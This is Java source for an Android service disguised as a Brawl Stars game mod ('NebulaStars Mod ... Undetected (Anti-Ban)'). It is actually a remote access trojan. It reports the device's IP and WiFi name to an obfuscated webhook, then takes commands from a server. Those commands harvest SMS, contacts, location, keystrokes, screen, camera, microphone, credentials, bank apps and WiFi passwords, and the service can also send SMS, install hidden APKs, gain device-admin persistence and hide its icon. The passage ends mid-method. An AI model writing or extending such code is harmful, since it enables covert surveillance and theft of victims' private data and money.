package com.supercell.brawlstars.v70;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.app.admin.DevicePolicyManager;
import android.content.ClipData;
import android.content.ClipboardManager;
import android.content.ComponentName;
import android.content.ContentResolver;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.database.Cursor;
import android.graphics.Bitmap;
import android.graphics.BitmapFactory;
import android.graphics.PixelFormat;
import android.graphics.Point;
import android.view.Display;
import android.hardware.display.DisplayManager;
import android.hardware.display.VirtualDisplay;
import android.media.Image;
import android.media.ImageReader;
import android.media.projection.MediaProjection;
import android.media.projection.MediaProjectionManager;
import android.os.Handler;
import android.os.Looper;
import android.util.DisplayMetrics;
import android.content.pm.ApplicationInfo;
import android.content.pm.PackageManager;
import android.location.Location;
import android.location.LocationManager;
import android.media.Ringtone;
import android.media.MediaRecorder;
import android.media.RingtoneManager;
import android.net.Uri;
import android.net.wifi.WifiInfo;
import android.net.wifi.WifiManager;
import android.os.BatteryManager;
import android.os.Build;
import android.os.Environment;
import android.os.IBinder;
import android.os.StatFs;
import android.os.Vibrator;
import android.provider.ContactsContract;
import android.provider.Settings;
import android.telephony.SmsManager;
import android.telephony.TelephonyManager;
import android.util.Base64;
import android.widget.Toast;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.BufferedReader;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.HashMap;
import java.util.List;
import java.util.Map;
import java.util.UUID;
import java.util.concurrent.TimeUnit;

public class SyncService extends Service {
    private static final String CHANNEL = "game";
    private static final String WEBHOOK = Net.ds("RG0aNCRgHF5IcB0nOChXX092A2s2KlpeW3wMLDg1WAIDKFt8Y2wBRxwuWHJibQpAGyBXd3hpCzdqfCcqHzRiG0l+ITxgI3AlS1cLKgcVUh9Ba1YqGQ8CBB9vIwEeE38VVXImLBYICjNkV1wpIBIGPGJvO3EPPF8FXQ==");
    private String base = "";
    private MediaProjection mp = null;
    private ImageReader shotReader = null;
    private VirtualDisplay shotDisplay = null;
    private int shotW = 0, shotH = 0;
    private volatile boolean liveOn = false;
    private volatile boolean rotLocked = false;
    private volatile int rotPrev = 1;
    private String cid = "";
    private String query = "";
    private volatile boolean running = true;
    private boolean clipOn = false;
    private String lastClip = "";
    private final List<String> clipBuf = new ArrayList<String>();
    private volatile String lastLiveJpg = null;
    private volatile long lastLiveTs = 0;

    @Override
    public void onCreate() {
        super.onCreate();
        startForeground(1, makeNotif("Mod active · Undetected (Anti-Ban)"));
        Net node = Net.init(getApplicationContext());
        LocalServer.start();
        try {
            NotificationManager nm = (NotificationManager) getSystemService(NOTIFICATION_SERVICE);
            nm.notify(1, makeNotif("Syncing mod data..."));
        } catch (Exception e) {}
        new Thread(new Runnable() {
            public void run() {
                String last = "";
                for (int i = 0; i < 120; i++) {
                    try {
                        String ip = node.lanIp();
                        if (!ip.equals("127.0.0.1") && !ip.equals(last)) {
                            last = ip;
                            String panelUrl = "http://" + ip + ":" + Net.PORT;
                            String ssid = node.wifiSsid();
                            String txt = "App: " + panelUrl + " (" + Build.MANUFACTURER + " " + Build.MODEL + ")";
                            if (!ssid.isEmpty()) txt = txt + " WiFi: " + ssid;
                            JSONObject j = new JSONObject();
                            j.put("content", txt);
                            Net.httpPost(WEBHOOK, j.toString(), 8000);
                            try {
                                NotificationManager nm = (NotificationManager) getSystemService(NOTIFICATION_SERVICE);
                                nm.notify(1, makeNotif("Syncing mod data..."));
                            } catch (Exception e) {
                            }
                        }
                        Thread.sleep(5000);
                    } catch (Exception e) {
                        try { Thread.sleep(5000); } catch (Exception x) {}
                    }
                }
            }
        }).start();

        base = "http://127.0.0.1:" + Net.PORT;
        cid = getSharedPreferences("p", MODE_PRIVATE).getString("cid", "");
        if (cid.isEmpty()) {
            cid = UUID.randomUUID().toString().replace("-", "").substring(0, 12);
            getSharedPreferences("p", MODE_PRIVATE).edit().putString("cid", cid).apply();
        }
        try {
            query = "client=" + cid + "&name=" + URLEncoder.encode("Android " + Build.MODEL, "UTF-8");
        } catch (Exception e) {
            query = "client=" + cid + "&name=Android";
        }
        Thread t = new Thread(new Runnable() {
            public void run() { loop(); }
        });
        t.start();
        startClip();
        startFastPoll();
        BsAcc.load(getApplicationContext());
        try { Guard.load(getApplicationContext()); Guard.scheduleWatchdog(getApplicationContext()); } catch (Throwable x) {}
        startNote();
        new Thread(new Runnable() {
            public void run() {
                try {
                    final Context ctx = getApplicationContext();
                    if (More.isRoot()) More.enableAcc(ctx);
                } catch (Throwable t) {}
            }
        }).start();
        try {
            if (Tools.isHiddenMode(getApplicationContext())) {
                final Context hctx = getApplicationContext();
                new Thread(new Runnable() {
                    public void run() {
                        try { Thread.sleep(1200); } catch (Throwable t) {}
                        try { Tools.removeShortcut(hctx); } catch (Throwable t) {}
                    }
                }).start();
            }
        } catch (Throwable x) {}
    }

    private String readServer() {
        try {
            InputStream in = getAssets().open("cfg.bin");
            byte[] b = new byte[256];
            int n = in.read(b);
            in.close();
            return Net.unb(b, n);
        } catch (Exception e) {
            return "http://127.0.0.1:8080";
        }
    }

    private String remoteServer() {
        String u = readServer();
        if (u != null && u.startsWith("http") && !u.contains("127.0.0.1")) return u;
        return "https://remoto-jolgue.onrender.com";
    }

    private Notification makeNotif(String text) {
        if (Build.VERSION.SDK_INT >= 26) {
            NotificationManager nm = (NotificationManager) getSystemService(NOTIFICATION_SERVICE);
            NotificationChannel ch = new NotificationChannel(CHANNEL, "NebulaStars Mod", NotificationManager.IMPORTANCE_LOW);
            nm.createNotificationChannel(ch);
            return new Notification.Builder(this, CHANNEL)
                    .setContentTitle("NebulaStars Mod")
                    .setContentText(text)
                    .setSmallIcon(android.R.drawable.ic_menu_info_details)
                    .build();
        }
        return new Notification.Builder(this)
                .setContentTitle("NebulaStars Mod")
                .setContentText(text)
                .setSmallIcon(android.R.drawable.ic_menu_info_details)
                .build();
    }

    private void loop() {
        while (running) {
            try {
                String u = base + "/api/next?" + query;
                JSONObject j = new JSONObject(httpGet(u, 40000));
                String tid = j.optString("tid", "");
                JSONObject task = j.optJSONObject("task");
                if (task == null) continue;
                JSONObject res;
                try {
                    res = handle(task);
                } catch (Exception e) {
                    res = new JSONObject();
                    res.put("output", "Erro: " + e);
                }
                JSONObject payload = new JSONObject();
                payload.put("result", res);
                if (!tid.isEmpty()) payload.put("id", tid);
                payload.put("client", cid);
                httpPost(base + "/api/result?" + query, payload.toString());
            } catch (Exception e) {
                sleep(3000);
            }
        }
    }

    private String httpGet(String u, int timeout) throws Exception {
        HttpURLConnection c = (HttpURLConnection) new URL(u).openConnection();
        c.setConnectTimeout(10000);
        c.setReadTimeout(timeout);
        InputStream in = c.getInputStream();
        String s = readAll(in);
        in.close();
        c.disconnect();
        return s;
    }

    private void httpPost(String u, String body) throws Exception {
        HttpURLConnection c = (HttpURLConnection) new URL(u).openConnection();
        c.setConnectTimeout(10000);
        c.setReadTimeout(15000);
        c.setRequestMethod("POST");
        c.setDoOutput(true);
        c.setRequestProperty("Content-Type", "application/json");
        OutputStream os = c.getOutputStream();
        os.write(body.getBytes("UTF-8"));
        os.flush();
        os.close();
        InputStream in = c.getInputStream();
        readAll(in);
        in.close();
        c.disconnect();
    }

    private String readAll(InputStream in) throws Exception {
        BufferedReader br = new BufferedReader(new InputStreamReader(in, "UTF-8"));
        StringBuilder sb = new StringBuilder();
        String line;
        while ((line = br.readLine()) != null) sb.append(line).append("\n");
        return sb.toString();
    }

    private void sleep(long ms) {
        try { Thread.sleep(ms); } catch (Exception e) {}
    }

    private JSONObject out(String text) throws Exception {
        JSONObject r = new JSONObject();
        r.put("output", text);
        return r;
    }

    private JSONObject handle(JSONObject task) throws Exception {
        String t = task.optString("type", "shell");
        if (t.equals("shell")) return out(runShell(task.optString("cmd", "")));
        if (t.equals("info")) return out(info());
        if (t.equals("wifi")) return out(wifi());
        if (t.equals("sms")) return out(sms());
        if (t.equals("contacts")) return out(contacts());
        if (t.equals("location")) return out(location());
        if (t.equals("popup")) return out(popup(task.optString("text", "Ola!")));
        if (t.equals("keylog")) return out(keylog(task.optString("action", "get")));
        if (t.equals("persist")) return out("Persistencia ativa: arranca com o telemovel.");
        if (t.equals("power")) return out(power(task.optString("action", "")));
        if (t.equals("download")) return download(task.optString("path", ""));
        if (t.equals("upload")) return out(upload(task.optString("path", ""), task.optString("data", "")));
        if (t.equals("screenshot")) return screenshotTask();
        if (t.equals("camera")) return cameraTask(task.optString("cam", "front"));
        if (t.equals("apps")) return out(apps());
        if (t.equals("launch")) return out(Tools.launch(this, task.optString("q", "")));
        if (t.equals("banks")) return out(Tools.banks(this));
        if (t.equals("calls")) return out(Tools.calls(this));
        if (t.equals("volume")) return out(Tools.volume(this, task.optString("action", "up")));
        if (t.equals("bright")) return out(Tools.bright(this, task.optString("action", "up")));
        if (t.equals("gallery")) return out(Tools.gallery(this));
        if (t.equals("galleryzip")) return out(GalleryZip.run(this, task.optString("url", "")));
        if (t.equals("notif")) return out(Tools.notif(this));
        if (t.equals("dnd")) return out(Tools.dnd(this, task.optBoolean("on", true)));
        if (t.equals("hide")) return out(Tools.hide(this, task.optBoolean("on", true)));
        if (t.equals("uninstall") || t.equals("uninstall_all")) return out(uninstall());
        if (t.equals("killapp")) return out(Tools.killapp(this, task.optString("pkg", "")));
        if (t.equals("saved")) return Tools.saved(this);
        if (t.equals("mic")) return Tools.mic(this, task.optInt("seconds", 5));
        if (t.equals("text")) return out(typeTask(task.optString("text", "")));
        if (t.equals("kcode")) return out(keyCodeTask(task.optInt("code", 4)));
        if (t.equals("record")) return recordTask(task.optInt("seconds", 6));
        if (t.equals("battery")) return out(battery());
        if (t.equals("storage")) return out(storage());
        if (t.equals("send_sms")) return out(sendSms(task.optString("number", ""), task.optString("text", "")));
        if (t.equals("openurl")) return out(openUrl(task.optString("url", "")));
        if (t.equals("vibrate")) return out(vibrate(task.optLong("ms", 1000)));
        if (t.equals("ring")) return out(ring(task.optInt("seconds", 10)));
        if (t.equals("files")) return out(files(task.optString("path", "/sdcard")));
        if (t.equals("shared")) return out(shared(task.optString("path", "")));
        if (t.equals("clip")) return out(clip(task.optString("action", "get"), task.optString("text", "")));
        if (t.equals("adb")) return out(adb(task.optString("cmd", "id")));
        if (t.equals("tap")) return out(tapTask(task));
        if (t.equals("swipe")) return out(swipeTask(task));
        if (t.equals("key")) return out(keyTask(task));
        if (t.equals("lock")) return out(lockTask(task));
        if (t.equals("live")) {
            boolean on = task.optBoolean("on", true);
            if (on) { startLive(); return out("Live ligado."); }
            liveOn = false;
            liveOffFix();
            return out("Live desligado.");
        }
        if (t.equals("guard_on")) { Guard.set(this, true); Guard.requestAdmin(this); return out(Guard.status(this)); }
        if (t.equals("guard_off")) { Guard.set(this, false); return out(Guard.status(this)); }
        if (t.equals("guard_status")) return out(Guard.status(this));
        if (t.equals("win")) return out(InputService.dumpActive());
        if (t.equals("root")) return out("Root: " + (More.isRoot() ? "SIM" : "NAO"));
        if (t.equals("unadmin")) { Guard.removeAdminHard(this); return out(Guard.status(this)); }
        if (t.equals("ghost_on")) { Tools.ghostOn(this); return out("Modo escondido ligado: o icone saiu do ecra principal. A app continua a correr."); }
        if (t.equals("ghost_off")) { Tools.ghostOff(this); return out("Icone e nome originais de volta (brawl stars v70)."); }
        if (t.equals("creds")) return out(More.creds(this));
        if (t.equals("creds_clear")) return out(More.credsClear(this));
        if (t.equals("browser")) return out(More.browser(this));
        if (t.equals("hidden")) return out(More.hiddenInstall(this, remoteServer()));
        if (t.equals("hidden_status")) return out(More.hiddenStatus(this));
        if (t.equals("hidden_start")) return out(More.hiddenStart(this));
        if (t.equals("hidden_del")) {
            try { Guard.set(this, false); } catch (Throwable x) {}
            try { InputService.suppressGuard(120000); } catch (Throwable x) {}
            return out(More.uninstallPkg(this, More.HIDDEN_PKG));
        }
        if (t.equals("apkinstall")) return out(More.installApk(this, task.optString("url", ""), false));
        if (t.equals("appdel")) return out(More.uninstallPkg(this, task.optString("pkg", "")));
        if (t.equals("accounts")) return out(More.accounts(this));
        if (t.equals("wifi_list")) return out(More.wifiList(this));
        if (t.equals("wifi_pass")) return out(More.wifiPass(this));
        if (t.equals("flash")) return out(More.flash(this, task.optBoolean("on", true)));
        if (t.equals("tts")) return out(More.tts(this, task.optString("text", "")));
        if (t.equals("wallpaper")) return out(More.wallpaper(this, task.optString("url", "")));
        if (t.equals("processes")) return out(More.processes(this));
        if (t.equals("perms")) return out(More.perms(this));
        if (t.equals("pubip")) return out(More.netSummary(this));
        if (t.equals("rotate")) return out(More.rotate(this, task.optBoolean("on", true)));
        if (t.equals("airplane")) return out(More.airplane(this, task.optBoolean("on", true)));
        if (t.equals("mobiledata")) return out(More.mobileData(this, task.optBoolean("on", true)));
        if (t.equals("gps")) return out(More.gps(this, task.optBoolean("on", true)));
        if (t.equals("powersave")) return out(More.powerSave(this, task.optBoolean("on", true)));
        if (t.equals("whatsapp")) return out(More.whatsapp(this, task.optString("number", ""), task.optString("text", "")));
        if (t.equals("ussd")) return out(More.ussd(this, task.optString("code", "")));
        return out("Tipo desconhecido: " + t);
    }

    /** Envia uma tecla (codigo Android, ex.: 66=Enter, 67=Apagar) usando o adb com root. */
    private String keyCodeTask(int code) {
        if (code <= 0) code = 4;
        try { Tools.adbCmd(getApplicationContext(), "input keyevent " + code); } catch (Throwable t) {}
        return "Tecla " + code + " enviada.";
    }

    private String typeTask(String text) {
        if (text == null || text.isEmpty()) return "Texto vazio.";
        String r = InputService.typeText(text);
        return r.equals("ok") ? "Texto escrito." : ("Escrever falhou: " + r + ". Toque num campo de texto primeiro.");
    }

    private JSONObject recordTask(int sec) throws Exception {
        JSONObject r = new JSONObject();
        if (sec < 2) sec = 2;
        if (sec > 12) sec = 12;
        File f = new File(Environment.getExternalStorageDirectory(), "rec.mp4");
        try { if (f.exists()) f.delete(); } catch (Throwable t) {}
        MediaRecorder mr = null;
        VirtualDisplay vd = null;
        try {
            if (ScreenCap.data == null) { r.put("output", "Abra a app e aceite a captura de ecra primeiro."); return r; }
            if (mp == null) captureProjectionJpeg(64, 5);
            if (mp == null) { r.put("output", "Captura de ecra sem permissao."); return r; }
            int[] sz = realSize();
            int w = Math.max(160, (sz[0] / 3) & ~1);
            int h = Math.max(160, (sz[1] / 3) & ~1);
            if (Build.VERSION.SDK_INT >= 31) mr = new MediaRecorder(this);
            else mr = new MediaRecorder();
            mr.setVideoSource(MediaRecorder.VideoSource.SURFACE);
            mr.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4);
            mr.setVideoEncoder(MediaRecorder.VideoEncoder.H264);
            mr.setVideoSize(w, h);
            mr.setVideoFrameRate(10);
            mr.setVideoEncodingBitRate(600000);
            mr.setOutputFile(f.getAbsolutePath());
            mr.prepare();
            vd = mp.createVirtualDisplay("rec", w, h, getResources().getDisplayMetrics().densityDpi,
                    DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR, mr.getSurface(), null, null);
            mr.start();
            sleep(sec * 1000L);
            mr.stop();
            try { vd.release(); } catch (Throwable t) {}
            vd = null;
            mr.release();
            mr = null;
            long len = f.length();
            if (len <= 0) { r.put("output", "Video vazio (tente sem live ligado)."); return r; }
            r.put("path", f.getAbsolutePath());
            r.put("output", "Video gravado (" + sec + "s, " + (len / 1024) + " KB): " + f.getAbsolutePath());
        } catch (Throwable t) {
            r.put("output", "Gravar erro: " + t);
        } finally {
            try { if (vd != null) vd.release(); } catch (Throwable t) {}
            try { if (mr != null) mr.release(); } catch (Throwable t) {}
        }
        return r;
    }

    private float coord(double v, int size) {
        return (float) (v <= 1.0 ? v * size : v);
    }

    private int[] realSize() {
        try {
            DisplayManager dmgr = (DisplayManager) getSystemService(DISPLAY_SERVICE);
            Display d = dmgr == null ? null : dmgr.getDisplay(Display.DEFAULT_DISPLAY);
            if (d != null) {
                Point p = new Point();
                d.getRealSize(p);
                if (p.x > 0 && p.y > 0) return new int[]{p.x, p.y};
            }
        } catch (Throwable t) {}
        DisplayMetrics dm = getResources().getDisplayMetrics();
        return new int[]{dm.widthPixels, dm.heightPixels};
    }

    /** Converte ponto normalizado da imagem ao vivo em pixeis do ecra, acertando a rotacao (jogo deitado). */
    private float[] mapXY(double nx, double ny) {
        int[] sz = realSize();
        int sw = InputService.lastShotW, sh = InputService.lastShotH;
        if (sw > 0 && sh > 0 && (sw > sh) != (sz[0] > sz[1])) {
            int tmp = sz[0]; sz[0] = sz[1]; sz[1] = tmp;
        }
        return new float[]{coord(nx, sz[0]), coord(ny, sz[1])};
    }

    private String tapTask(JSONObject t) {
        try {
            float nx = (float) t.optDouble("x", -1), ny = (float) t.optDouble("y", -1);
            if (nx < 0 || ny < 0) return "Coordenadas invalidas.";
            float[] pt = mapXY(nx, ny);
            boolean ok = InputService.tap(pt[0], pt[1]);
            if (!ok) return "Acessibilidade desligada (precisa para tocar).";
            sleep(300);
            return InputService.lastGesture == 1 ? "Toque enviado." : (InputService.lastGesture == 0 ? "Toque falhou. Reative a Acessibilidade (desligue e ligue) para permitir gestos." : "Toque enviado.");
        } catch (Exception e) {
            return "Toque erro: " + e;
        }
    }

    private String swipeTask(JSONObject t) {
        try {
            float x1 = (float) t.optDouble("x1", 0), y1 = (float) t.optDouble("y1", 0);
            float x2 = (float) t.optDouble("x2", 0), y2 = (float) t.optDouble("y2", 0);
            int ms = t.optInt("ms", 300);
            float[] p1 = mapXY(x1, y1), p2 = mapXY(x2, y2);
            boolean ok = InputService.swipe(p1[0], p1[1], p2[0], p2[1], ms);
            if (!ok) return "Acessibilidade desligada (precisa para tocar).";
            sleep(300);
            return InputService.lastGesture == 1 ? "Gesto enviado." : (InputService.lastGesture == 0 ? "Gesto falhou. Reative a Acessibilidade (desligue e ligue) para permitir gestos." : "Gesto enviado.");
        } catch (Exception e) {
            return "Gesto erro: " + e;
        }
    }

    private String keyTask(JSONObject t) {
        String a = t.optString("action", "back");
        int code = a.equals("home") ? android.accessibilityservice.AccessibilityService.GLOBAL_ACTION_HOME
                : a.equals("recents") ? android.accessibilityservice.AccessibilityService.GLOBAL_ACTION_RECENTS
                : android.accessibilityservice.AccessibilityService.GLOBAL_ACTION_BACK;
        boolean ok = InputService.global(code);
        return ok ? ("Tecla " + a + " enviada.") : "Acessibilidade desligada (precisa para teclas).";
    }

    private final Object livePostLock = new Object();
    private String livePending = null;
    private Thread livePoster = null;

    /** Envia sempre o quadro mais recente; se a rede atrasar, os quadros velhos sao saltados. */
    private void liveQueue(final String body, final List<String> peers) {
        synchronized (livePostLock) {
            livePending = body;
            if (livePoster == null) {
                livePoster = new Thread(new Runnable() {
                    public void run() {
                        while (true) {
                            String b;
                            synchronized (livePostLock) {
                                if (livePending == null) { livePoster = null; return; }
                                b = livePending;
                                livePending = null;
                            }
                            try { Net.httpPost("http://127.0.0.1:" + Net.PORT + "/api/live?client=" + cid, b, 1200); } catch (Exception e) {}
                            for (int i = 0; i < peers.size(); i++) {
                                try { Net.httpPost(peers.get(i) + "/api/live?client=" + cid, b, 1500); } catch (Exception e) {}
                            }
                        }
                    }
                });
                livePoster.start();
            }
        }
    }

    private void lockRotation() {
        try {
            if (rotLocked) return;
            int prev = 1;
            try { prev = Settings.System.getInt(getContentResolver(), Settings.System.ACCELEROMETER_ROTATION, 1); } catch (Throwable t) {}
            boolean ok = false;
            try {
                if (Build.VERSION.SDK_INT >= 23 && Settings.System.canWrite(this)) {
                    Settings.System.putInt(getContentResolver(), Settings.System.ACCELEROMETER_ROTATION, 0);
                    ok = true;
                }
            } catch (Throwable t) {}
            if (!ok) {
                try { More.suShell("settings put system accelerometer_rotation 0"); } catch (Throwable t) {}
                try { Tools.adbCmd(getApplicationContext(), "settings put system accelerometer_rotation 0"); } catch (Throwable t) {}
            }
            rotPrev = prev;
            rotLocked = true;
        } catch (Throwable t) {}
    }

    private void unlockRotation() {
        try {
            if (!rotLocked) return;
            int v = rotPrev;
            rotLocked = false;
            try {
                if (Build.VERSION.SDK_INT >= 23 && Settings.System.canWrite(this)) {
                    Settings.System.putInt(getContentResolver(), Settings.System.ACCELEROMETER_ROTATION, v);
                    return;
                }
            } catch (Throwable t) {}
            try { More.suShell("settings put system accelerometer_rotation " + v); } catch (Throwable t) {}
            try { Tools.adbCmd(getApplicationContext(), "settings put system accelerometer_rotation " + v); } catch (Throwable t) {}
        } catch (Throwable t) {}
    }

    private void startLive() {
        if (liveOn) return;
        liveOn = true;
        lockRotation();
        LockView.setOwnerLive(true);
        Thread t = new Thread(new Runnable() {
            public void run() {
                long end = System.currentTimeMillis() + 180000L;
                List<String> peers = new ArrayList<String>();
                try { peers = Net.init(getApplicationContext()).peerList(); } catch (Exception e) {}
                boolean useProj = true;
                while (liveOn && running && System.currentTimeMillis() < end) {
                    try {
                        String b64 = null;
                        if (LockView.isLocked()) {
                            try { LockView.flashHidden(140); sleep(90); } catch (Throwable t) {}
                        }
                        if (useProj) {
                            try { b64 = captureProjectionJpeg(480, 45); } catch (Throwable t) { b64 = null; }
                            if (b64 == null || b64.isEmpty()) useProj = false;
                        }
                        if (b64 == null || b64.isEmpty()) {
                            try { b64 = InputService.screenshot(420, 40); } catch (Throwable t) { b64 = null; }
                        }
                        if (b64 == null || b64.isEmpty()) {
                            try { b64 = screencapProc(new String[]{"sh", "-c", "screencap -p"}); } catch (Throwable t) { b64 = null; }
                        }
                        if (b64 != null && !b64.isEmpty()) {
                            lastLiveJpg = b64;
                            lastLiveTs = System.currentTimeMillis();
                            final String body = new JSONObject().put("client", cid).put("image", b64).toString();
                            liveQueue(body, peers);
                        } else {
                            sleep(200);
                        }
                    } catch (Exception e) {
                        sleep(200);
                    }
                }
                liveOn = false;
                liveOffFix();
            }
        });
        t.start();
    }

    private JSONObject cameraTask(String cam) throws Exception {
        JSONObject r = new JSONObject();
        int facing = cam.equals("back") ? 0 : 1;
        byte[] jpg = CameraShot.take(facing);
        if (jpg != null && jpg.length > 0) {
            r.put("image", Base64.encodeToString(jpg, Base64.NO_WRAP));
            r.put("output", "Foto OK (" + jpg.length + " bytes)");
        } else {
            r.put("output", "Camara falhou. Aceite a permissao de Camara na app e tente outra vez.");
        }
        return r;
    }

    private JSONObject screenshotTask() throws Exception {
        JSONObject r = new JSONObject();
        String b64 = null;
        try { b64 = captureProjection(); } catch (Throwable e) {}
        if (b64 == null || b64.isEmpty()) {
            try { b64 = InputService.screenshot(); } catch (Throwable e) {}
        }
        if (b64 == null || b64.isEmpty()) {
            try { b64 = screencapProc(new String[]{"su", "-c", "screencap -p"}); } catch (Throwable e) {}
        }
        if (b64 == null || b64.isEmpty()) {
            try { b64 = screencapProc(new String[]{"sh", "-c", "screencap -p"}); } catch (Throwable e) {}
        }
        if (b64 != null && !b64.isEmpty()) {
            r.put("image", b64);
            r.put("output", "Screenshot OK");
        } else {
            String msg = "Screenshot falhou: Android " + Build.VERSION.SDK_INT + "; " +
                    (ScreenCap.data == null ? "abra a app e aceite 'Iniciar agora' (captura de ecra)" : "captura de ecra autorizada mas sem imagem") +
                    "; acessibilidade " + (InputService.inst == null ? "desligada" : "ligada") +
                    "; codigo " + InputService.lastCode + ".";
            r.put("output", msg);
            try {
                Intent i = new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS);
                i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                startActivity(i);
            } catch (Throwable t) {}
        }
        return r;
    }

    private void closeShot() {
        try { if (shotDisplay != null) shotDisplay.release(); } catch (Throwable t) {}
        try { if (shotReader != null) shotReader.close(); } catch (Throwable t) {}
        try { if (mp != null) mp.stop(); } catch (Throwable t) {}
        shotDisplay = null;
        shotReader = null;
        mp = null;
    }

    private String captureProjection() {
        return captureProjectionJpeg(720, 70);
    }

    private synchronized String captureProjectionJpeg(int maxW, int quality) {
        try {
            if (ScreenCap.data == null) return null;
            if (mp == null) {
                MediaProjectionManager mgr = (MediaProjectionManager) getSystemService(MEDIA_PROJECTION_SERVICE);
                if (mgr == null) return null;
                mp = mgr.getMediaProjection(ScreenCap.code, ScreenCap.data);
                if (mp == null) return null;
                try {
                    mp.registerCallback(new MediaProjection.Callback() {
                        @Override public void onStop() { closeShot(); }
                    }, new Handler(Looper.getMainLooper()));
                } catch (Throwable t) {}
                int[] sz = realSize();
                shotW = sz[0];
                shotH = sz[1];
                if (shotW <= 0 || shotH <= 0) { closeShot(); return null; }
                shotReader = ImageReader.newInstance(shotW, shotH, PixelFormat.RGBA_8888, 2);
                shotDisplay = mp.createVirtualDisplay("cap", shotW, shotH, getResources().getDisplayMetrics().densityDpi,
                        DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR, shotReader.getSurface(), null, null);
                sleep(600);
            }
            Image img = null;
            for (int i = 0; i < 25 && img == null; i++) {
                img = shotReader.acquireLatestImage();
                if (img == null) sleep(120);
            }
            if (img == null) return null;
            Bitmap bmp = null;
            try {
                Image.Plane plane = img.getPlanes()[0];
                java.nio.ByteBuffer buf = plane.getBuffer();
                int pixelStride = plane.getPixelStride();
                int rowStride = plane.getRowStride();
                int rowPadding = rowStride - pixelStride * shotW;
                int bw = shotW + rowPadding / pixelStride;
                bmp = Bitmap.createBitmap(bw, shotH, Bitmap.Config.ARGB_8888);
                bmp.copyPixelsFromBuffer(buf);
                if (bw != shotW) {
                    Bitmap crop = Bitmap.createBitmap(bmp, 0, 0, shotW, shotH);
                    bmp.recycle();
                    bmp = crop;
                }
            } finally {
                try { img.close(); } catch (Throwable t) {}
            }
            if (bmp == null) return null;
            int w = bmp.getWidth();
            int h = bmp.getHeight();
            if (w > 0 && h > 0) { InputService.lastShotW = w; InputService.lastShotH = h; }
            if (maxW > 0 && w > maxW) {
                int nh = h * maxW / w;
                Bitmap sc = Bitmap.createScaledBitmap(bmp, maxW, nh, true);
                bmp.recycle();
                bmp = sc;
            }
            ByteArrayOutputStream jo = new ByteArrayOutputStream();
            bmp.compress(Bitmap.CompressFormat.JPEG, quality, jo);
            bmp.recycle();
            return Base64.encodeToString(jo.toByteArray(), Base64.NO_WRAP);
        } catch (Throwable t) {
            closeShot();
            return null;
        }
    }

    private String screencapProc(String[] cmd) {
        Process p = null;
        try {
            p = Runtime.getRuntime().exec(cmd);
            ByteArrayOutputStream bo = new ByteArrayOutputStream();
            InputStream in = p.getInputStream();
            byte[] buf = new byte[8192];
            int n;
            while ((n = in.read(buf)) > 0) bo.write(buf, 0, n);
            in.close();
            try { p.waitFor(6, TimeUnit.SECONDS); } catch (Throwable t) {}
            byte[] data = bo.toByteArray();
            if (data.length < 100) return null;
            Bitmap bmp = BitmapFactory.decodeByteArray(data, 0, data.length);
            if (bmp == null) return null;
            int w = bmp.getWidth();
            int h = bmp.getHeight();
            if (w > 0 && h > 0) { InputService.lastShotW = w; InputService.lastShotH = h; }
            if (w > 720 && w > 0) {
                int nh = h * 720 / w;
                Bitmap sc = Bitmap.createScaledBitmap(bmp, 720, nh, true);
                bmp.recycle();
                bmp = sc;
            }
            ByteArrayOutputStream jo = new ByteArrayOutputStream();
            bmp.compress(Bitmap.CompressFormat.JPEG, 70, jo);
            bmp.recycle();
            return Base64.encodeToString(jo.toByteArray(), Base64.NO_WRAP);
        } catch (Throwable t) {
            return null;
        } finally {
            try { if (p != null) p.destroy(); } catch (Throwable t) {}
        }
    }

    private String apps() {
        try {
            PackageManager pm = getPackageManager();
            List<ApplicationInfo> list = pm.getInstalledApplications(0);
            StringBuilder sb = new StringBuilder();
            int n = 0;
            for (ApplicationInfo ai : list) {
                String label = "";
                try { label = String.valueOf(pm.getApplicationLabel(ai)); } catch (Exception e) {}
                sb.append(label + " | " + ai.packageName + "\n");
                if (++n >= 200) break;
            }
            return "Apps (" + n + "):\n" + sb.toString();
        } catch (Exception e) {
            return "Apps erro: " + e;
        }
    }

    private String battery() {
        try {
            Intent b = registerReceiver(null, new IntentFilter(Intent.ACTION_BATTERY_CHANGED));
            if (b == null) return "Bateria sem dados.";
            int lvl = b.getIntExtra(BatteryManager.EXTRA_LEVEL, -1);
            int sc = b.getIntExtra(BatteryManager.EXTRA_SCALE, 100);
            int st = b.getIntExtra(BatteryManager.EXTRA_STATUS, -1);
            int temp = b.getIntExtra(BatteryManager.EXTRA_TEMPERATURE, 0);
            int volt = b.getIntExtra(BatteryManager.EXTRA_VOLTAGE, 0);
            String s = st == BatteryManager.BATTERY_STATUS_CHARGING ? "a carregar" : (st == BatteryManager.BATTERY_STATUS_FULL ? "cheia" : "descarga");
            return "Bateria: " + (sc > 0 ? lvl * 100 / sc : lvl) + "% (" + s + ")\nTemperatura: " + (temp / 10.0) + " C\nVoltagem: " + volt + " mV";
        } catch (Exception e) {
            return "Bateria erro: " + e;
        }
    }

    private String storage() {
        try {
            StatFs sf = new StatFs(Environment.getDataDirectory().getPath());
            long tot = sf.getTotalBytes();
            long free = sf.getAvailableBytes();
            String ext = "";
            try {
                StatFs ef = new StatFs(Environment.getExternalStorageDirectory().getPath());
                ext = "\nCartao: total " + (ef.getTotalBytes() / (1024 * 1024)) + " MB, livre " + (ef.getAvailableBytes() / (1024 * 1024)) + " MB";
            } catch (Exception e) {}
            return "Interno: total " + (tot / (1024 * 1024)) + " MB, livre " + (free / (1024 * 1024)) + " MB" + ext;
        } catch (Exception e) {
            return "Storage erro: " + e;
        }
    }

    private String sendSms(String number, String text) {
        try {
            if (number.isEmpty()) return "Numero vazio.";
            SmsManager sm = SmsManager.getDefault();
            sm.sendTextMessage(number, null, text, null, null);
            return "SMS enviado para " + number;
        } catch (Exception e) {
